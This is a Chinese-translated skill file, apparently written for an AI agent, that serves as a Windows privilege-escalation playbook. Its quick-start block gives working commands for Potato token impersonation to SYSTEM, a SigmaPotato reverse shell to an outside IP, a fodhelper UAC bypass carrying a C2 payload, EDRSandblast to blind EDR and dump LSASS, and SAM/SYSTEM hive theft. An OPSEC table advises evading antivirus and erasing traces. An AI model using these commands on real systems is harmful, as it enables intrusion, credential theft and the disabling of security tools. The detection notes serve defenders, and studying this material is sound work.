---
name: privesc-windows
title: Windows 提权
description: 用于在 Windows 主机上提升权限时——SeImpersonate Potato 链（GodPotato/PrintNotifyPotato）、服务与 DLL 劫持、UAC 绕过（fodhelper/ICMLuaUtil）、内核提权 + BYOVD（CVE-2025-29824）、令牌权限滥用、LSASS/SAM/DPAPI 凭据窃取
platforms: [all]
severity_hint: 按实际影响评估
tags: [offensive-claude, privesc-windows]
source: https://github.com/hypnguyen1209/offensive-claude/blob/main/skills/privesc-windows/SKILL.md
license: MIT
author: hypnguyen1209
---

# Windows 提权

## 使用场景

- 已在 Windows 上获得初始 shell / 立足点，需要到达 Administrator 或 NT AUTHORITY\SYSTEM
- Shell 以服务账户（IIS APPPOOL、MSSQL、Local/Network Service）运行，并持有 `SeImpersonatePrivilege`
- 本地管理员组成员的标准用户 → 通过 UAC 绕过（中完整性 → 高完整性）成为管理员
- 在主机上搜寻服务 / DLL / 计划任务配置错误
- 通过未修补的本地 CVE 或自带易受攻击驱动（BYOVD）进行内核提权（管理员 → 内核/PPL）
- 滥用特权令牌权限（`SeBackup`/`SeRestore`/`SeTakeOwnership`/`SeLoadDriver`/`SeDebug`）
- 本地凭据窃取（LSASS、SAM/SYSTEM、DPAPI）以支撑横向移动

## 技术映射

| 技术 | ATT&CK | CWE | 参考 | 脚本 |
|-----------|--------|-----|-----------|--------|
| 自动化枚举（winPEAS/Seatbelt/PrivescCheck） | T1082, T1518 | CWE-1188 | references/enumeration-triage.md | scripts/win_privesc_triage.ps1 |
| 令牌权限研判 + FullPowers 恢复 | T1134.001 | CWE-269 | references/enumeration-triage.md | scripts/win_privesc_triage.ps1 |
| SeImpersonate Potato（GodPotato/SigmaPotato/PrintNotify） | T1134.001, T1134.002 | CWE-269 | references/token-impersonation-potatoes.md | scripts/check_potato.py |
| 命名管道 / 令牌模拟原语 | T1134.001 | CWE-269 | references/token-impersonation-potatoes.md | scripts/check_potato.py |
| 未加引号的服务路径 | T1574.009 | CWE-428 | references/service-dll-hijacking.md | scripts/service_hijack_audit.ps1 |
| 弱服务 ACL / SERVICE_CHANGE_CONFIG | T1543.003 | CWE-732 | references/service-dll-hijacking.md | scripts/service_hijack_audit.ps1 |
| DLL / phantom DLL 劫持（CVE-2025-1729、CVE-2024-28827） | T1574.001, T1574.010 | CWE-427 | references/service-dll-hijacking.md | scripts/service_hijack_audit.ps1 |
| UAC 绕过——fodhelper/computerdefaults/eventvwr | T1548.002 | CWE-269 | references/uac-bypass.md | scripts/uac_bypass.ps1 |
| UAC 绕过——ICMLuaUtil / IEditionUpgradeManager COM | T1548.002 | CWE-269 | references/uac-bypass.md | scripts/uac_bypass.ps1 |
| AlwaysInstallElevated MSI | T1548.002 | CWE-250 | references/uac-bypass.md | scripts/uac_bypass.ps1 |
| 内核提权 CVE（CLFS CVE-2025-29824/32701；CVE-2025-62215） | T1068 | CWE-416, CWE-362 | references/kernel-byovd.md | scripts/byovd_loader.c |
| BYOVD 管理员→内核 / 使 EDR 失明（CVE-2025-7771、EDRSandblast） | T1068, T1562.001 | CWE-782 | references/kernel-byovd.md | scripts/byovd_loader.c |
| 特权令牌权限（SeBackup/SeRestore/SeLoadDriver/SeDebug） | T1134, T1068 | CWE-269 | references/kernel-byovd.md | scripts/byovd_loader.c |
| LSASS 转储（comsvcs / PssCaptureSnapshot / nanodump） | T1003.001 | CWE-522 | references/credential-harvesting.md | - |
| SAM/SYSTEM + VSS 离线 secretsdump | T1003.002 | CWE-522 | references/credential-harvesting.md | - |
| DPAPI / 凭据保管库 / 浏览器机密 | T1555.004, T1555.003 | CWE-522 | references/credential-harvesting.md | - |

## 快速开始

```powershell
# 0. 身份 + 令牌权限——这决定整个策略
whoami /priv /groups
powershell -ep bypass -File scripts/win_privesc_triage.ps1 -Quick

# 1. 完整自动化枚举（选择对 AV 最安全的方式）
.\PrivescCheck.ps1; Invoke-PrivescCheck -Extended -Report pc_%COMPUTERNAME% -Format TXT,HTML
.\Seatbelt.exe -group=all -full        # 自行编译；不要信任预编译二进制
.\winPEASany_ofs.bat                    # .bat 变体比 .exe 更不容易被 AV 标记

# 2a. 拥有 SeImpersonate* 的服务账户 shell -> 用 Potato 提权到 SYSTEM
python3 scripts/check_potato.py --priv "$(whoami /priv)"   # 为主机选择正确的 Potato
.\GodPotato-NET4.exe -cmd "cmd /c whoami"                  # Server 2012-2022，无需出网
.\SigmaPotato.exe --revshell 10.10.14.5 443                # 无文件 .NET 反射变体
# 令牌被剥离（Local/Network Service）？先恢复权限：
.\FullPowers.exe -c "C:\Windows\Tasks\GodPotato-NET4.exe -cmd cmd" -z

# 2b. 没有 SeImpersonate -> 搜寻服务/DLL/计划任务配置错误
powershell -ep bypass -File scripts/service_hijack_audit.ps1   # 未加引号/弱 ACL/可写二进制/PATH

# 2c. 本地管理员组中的标准用户，UAC 开启 -> 绕过到高完整性
powershell -ep bypass -File scripts/uac_bypass.ps1 -Method fodhelper -Payload "cmd.exe /c <c2>"

# 2d. 已是管理员 -> 通过 BYOVD 进入内核/PPL；然后窃取凭据
#     （先确认该驱动不在当前版本的 Microsoft 阻止列表上）
.\EDRSandblast.exe --kernelmode dump_lsass --usermode unhook

# 3. 凭据（从 SYSTEM/管理员运行）——PssCaptureSnapshot 的用法见 references/credential-harvesting.md
#    / comsvcs MiniDump / nanodump 的战术与 OPSEC（在主机外解析转储）。
pypykatz lsa minidump lsass.dmp                           # 在主机外离线解析已获取的转储
reg save HKLM\SAM sam.bak & reg save HKLM\SYSTEM sys.bak  # impacket-secretsdump -sam sam.bak -system sys.bak LOCAL
```

## OPSEC 与检测（摘要）

| 技术 | 遥测 / IOC | 检测（Sigma / EDR） | OPSEC 备注 |
|-----------|-----------------|--------------------------|------------|
| winPEAS/Seatbelt 枚举 | 大量注册表/WMI/服务查询；磁盘上存在 winPEAS.exe（极易被 AV 标记） | EDR 基于 winPEAS/Seatbelt 名称+哈希的黑客工具特征 | 自行编译 Seatbelt；优先使用 `.bat`/混淆的 winPEAS 或内存加载 `PrivescCheck.ps1` |
| Potato（Impersonate） | DCOM/OXID RPC、命名管道创建；IIS/MSSQL 工作进程下出现 SYSTEM 子进程 | Sigma `win_susp_potato`；4674/4688 事件中 w3wp/sqlservr 下出现 SYSTEM 子进程 | 匹配仍然开放的 COM/RPC 暴露面；PrintNotifyPotato 规避 Defender 会拦截的 RPC 重定向器 |
| 服务劫持 | 7045 服务安装；`sc config` binpath 变更；服务二进制写入 | Sigma `win_susp_service_path`/`sc_config`；4697/7045 + 新二进制哈希 | 事后恢复原始 binPath/二进制；把 payload 放在 `C:\Windows` 之外 |
| DLL/phantom 劫持 | SYSTEM 进程从可写/ProgramData/%PATH% 目录加载非微软 DLL | Elastic `phantom_dll`；Sysmon EID 7 异常路径下的未签名 DLL | 代理真实 DLL 以保持应用稳定；执行后清理投放的 DLL |
| UAC 绕过 | HKCU 中 `ms-settings`/`mscfile` shell\open\command 写入；fodhelper 子进程 cmd | Elastic `LUA://HdAutoAp` 令牌属性；Sigma fodhelper/eventvwr 注册表劫持 | 使用 reg 符号链接 + 键重命名（UACME m3.5+）；触发后立即删除 HKCU 键 |
| 内核提权 / BYOVD | 新的第三方 `.sys` 加载（7045/6）；低权限进程持有 SYSTEM 令牌；EDR 驱动被卸载 | Sigma `vuln_driver_load`；MS 易受攻击驱动阻止列表；ETWTi 令牌交换 | 驱动加载动静大且持久——确认未被列入阻止列表；卸载并删除 `.sys`；恢复 LSTAR/MSR |
| LSASS 转储 | 打开 lsass 的句柄带 PROCESS_VM_READ/DUP；comsvcs MiniDump 命令行；磁盘上的 .dmp | Sysmon EID 10 调用栈 dbghelp/dbgcore；Splunk comsvcs MiniDump；Elastic PssCaptureSnapshot | 使用快照/句柄复制 + 主机外解析；避免字面文件名 `lsass.dmp`；清理转储 |
| SAM/VSS | `reg save HKLM\SAM`；`vssadmin create shadow`；GLOBALROOT 复制 | Sigma `reg_save_sam`；8222 VSS；vssadmin 进程创建 | 删除卷影副本 + .bak 配置单元；用 secretsdump LOCAL 离线解析 |
| DPAPI/保管库 | 读取 `\Microsoft\Protect\*` 主密钥 + `\Credentials\*` 数据块 | EDR 对 DPAPI 目录的访问；lsass 的 `dpapi::` 调用 | 使用主密钥/域备份密钥在主机外解密；只触碰目标用户的数据块 |

## 深入阅读

- **references/enumeration-triage.md** —— 从 `whoami /priv` + 组 + 完整性级别出发的决策树；winPEAS/Seatbelt/PrivescCheck/SharpUp 的使用与 AV 取舍；令牌权限分类表；FullPowers 剥离令牌恢复；autologon / 存储凭据 / GPP / 计划任务 XML 枚举。
- **references/token-impersonation-potatoes.md** —— 令牌模型（主令牌 vs 模拟令牌、级别），完整的 2024-2026 Potato 家族（GodPotato、SigmaPotato、PrintNotifyPotato、DCOMPotato、EfsPotato、RoguePotato、PrintSpoofer、JuicyPotatoNG），按操作系统选择，命名管道 + `DuplicateTokenEx`/`CreateProcessWithTokenW` 原语，检测。
- **references/service-dll-hijacking.md** —— 未加引号的服务路径（CWE-428）、弱 ACL / `SERVICE_CHANGE_CONFIG` / 可写二进制、DLL 搜索顺序 + KnownDLLs、带真实 2025 案例的 phantom DLL 劫持（CVE-2025-1729 Lenovo TPQM、CVE-2024-28827 Checkmk）、DLL 代理桩、计划任务滥用。
- **references/uac-bypass.md** —— 自动提权二进制模型；fodhelper/computerdefaults/eventvwr/sdclt 注册表劫持；ICMLuaUtil 与 IEditionUpgradeManager COM 提权（2024-2025 现状）；SilentCleanup 环境变量劫持；AlwaysInstallElevated MSI；注册表符号链接规避；`LUA://HdAutoAp` 检测。
- **references/kernel-byovd.md** —— 2025 年内核提权 CVE（CLFS CVE-2025-29824 与 CVE-2025-32701 在野利用、Win32k CVE-2025-24983、内核竞态 CVE-2025-62215）；BYOVD 原理 + DSE/阻止列表缺口；LOLDrivers、EDRSandblast、GodFault/PPLFault 无驱动方案；MSR/LSTAR ring-0；特权令牌权限滥用（SeBackup/SeRestore/SeTakeOwnership/SeLoadDriver/SeDebug）。
- **references/credential-harvesting.md** —— LSASS 转储（comsvcs LOLBin、PssCaptureSnapshot、句柄复制、nanodump、直接系统调用），PPL/RunAsPPL 绕过，SAM/SYSTEM + VSS 卷影副本，离线 secretsdump/pypykatz，DPAPI 主密钥 + 域备份密钥，浏览器/凭据保管库机密，每种方法的检测。

---

> 来源：[offensive-claude](https://github.com/hypnguyen1209/offensive-claude/blob/main/skills/privesc-windows/SKILL.md)
> 作者：hypnguyen1209；许可证：MIT
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
> 上游 references/scripts 未随本技能导入；需要时请查看 source 中的同目录文件。
